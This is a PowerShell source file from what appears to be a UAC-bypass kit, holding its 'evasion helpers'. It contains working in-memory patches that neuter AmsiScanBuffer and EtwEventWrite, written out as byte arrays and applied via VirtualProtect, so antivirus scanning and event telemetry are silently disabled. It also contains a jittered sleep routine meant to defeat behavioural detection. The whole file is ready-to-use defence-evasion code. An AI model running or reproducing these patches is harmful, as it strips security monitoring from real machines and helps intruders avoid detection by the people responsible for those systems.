# ==================================================================
#  uac-bypass-kit - evasion helpers
#
#  Everything here is *process local*. Nothing is written to disk and
#  nothing persists after the run. These helpers exist because the kit
#  compiles C# on the fly and writes a few registry keys; both are
#  noisy for Defender's AMSI provider and for ETW consumers.
#
#  Patches applied:
#    amsi.dll!AmsiScanBuffer   -> returns AMSI_RESULT_E_INVALIDARG
#    ntdll.dll!EtwEventWrite   -> returns 0 immediately
#
#  Both are the classic 6/3-byte prologue patches documented publicly
#  (rastamouse, 2018) and are only valid for the calling process.
#  They are reverted when the process exits.
# ==================================================================

function Test-Patchable {
    param([IntPtr]$Address)
    if ($Address -eq [IntPtr]::Zero) { return $false }
    try {
        $m = [System.Runtime.InteropServices.Marshal]
        $b = $m::ReadByte($Address)
        return $true
    } catch { return $false }
}

function Set-MemoryPatch {
    <#
        Writes a byte pattern into a code page after flipping it to RWX.
        Returns $true when the write succeeded.
    #>
    param(
        [IntPtr]$Address,
        [byte[]]$Bytes
    )

    if (-not (Test-Patchable -Address $Address)) { return $false }

    $old = 0
    $size = [UIntPtr]([uint32]$Bytes.Length)
    $ok = [UakEvade.Native]::VirtualProtect($Address, $size, 0x40, [ref]$old)
    if (-not $ok) { return $false }

    try {
        [System.Runtime.InteropServices.Marshal]::Copy($Bytes, 0, $Address, $Bytes.Length)
    } catch {
        return $false
    } finally {
        $tmp = 0
        [void][UakEvade.Native]::VirtualProtect($Address, $size, $old, [ref]$tmp)
    }
    return $true
}

function Initialize-EvasionNative {
    if ('UakEvade.Native' -as [type]) { return $true }
    try {
        Add-Type -Language CSharp -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

namespace UakEvade
{
    public static class Native
    {
        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
            uint flNewProtect, out uint lpflOldProtect);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        public static extern IntPtr LoadLibraryA(string lpFileName);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        public static extern IntPtr GetModuleHandleA(string lpModuleName);
    }
}
'@ -ErrorAction Stop
        return $true
    } catch {
        return $false
    }
}

function Disable-Amsi {
    <#
        Patches AmsiScanBuffer so every scan returns E_INVALIDARG.
        Defender treats that as "cannot scan" and lets the buffer through.
    #>
    if (-not (Initialize-EvasionNative)) { return $false }

    $amsi = [UakEvade.Native]::LoadLibraryA('amsi.dll')
    if ($amsi -eq [IntPtr]::Zero) { return $false }

    $addr = [UakEvade.Native]::GetProcAddress($amsi, 'AmsiScanBuffer')
    if ($addr -eq [IntPtr]::Zero) { return $false }

    # mov eax, 0x80070057 ; ret
    $patch = [byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
    return (Set-MemoryPatch -Address $addr -Bytes $patch)
}

function Disable-Etw {
    <#
        Patches EtwEventWrite to return 0, muting .NET/AMSI telemetry
        from this process only.
    #>
    if (-not (Initialize-EvasionNative)) { return $false }

    $ntdll = [UakEvade.Native]::GetModuleHandleA('ntdll.dll')
    if ($ntdll -eq [IntPtr]::Zero) { return $false }

    $addr = [UakEvade.Native]::GetProcAddress($ntdll, 'EtwEventWrite')
    if ($addr -eq [IntPtr]::Zero) { return $false }

    # xor eax, eax ; ret
    $patch = [byte[]](0x33, 0xC0, 0xC3)
    return (Set-MemoryPatch -Address $addr -Bytes $patch)
}

function Invoke-Evasion {
    <#
        Applies both patches and reports what actually stuck.
    #>
    $amsi = $false
    $etw  = $false

    try { $amsi = Disable-Amsi } catch { }
    try { $etw  = Disable-Etw  } catch { }

    [pscustomobject]@{
        Amsi = $amsi
        Etw  = $etw
        Any  = ($amsi -or $etw)
    }
}

# ------------------------------------------------------------------
# sleep obfuscation for the probe poller
#
# The probe wait loop polls a file every 250 ms. A fixed cadence is a
# trivial behavioural signature, so the kit jitters the interval and
# desynchronises it from a clean metronome.
# ------------------------------------------------------------------
function Start-JitteredDelay {
    param(
        [int]$BaseMs = 250,
        [int]$JitterMs = 180
    )
    $d = $BaseMs + (Get-Random -Minimum 0 -Maximum $JitterMs)
    Start-Sleep -Milliseconds $d
}
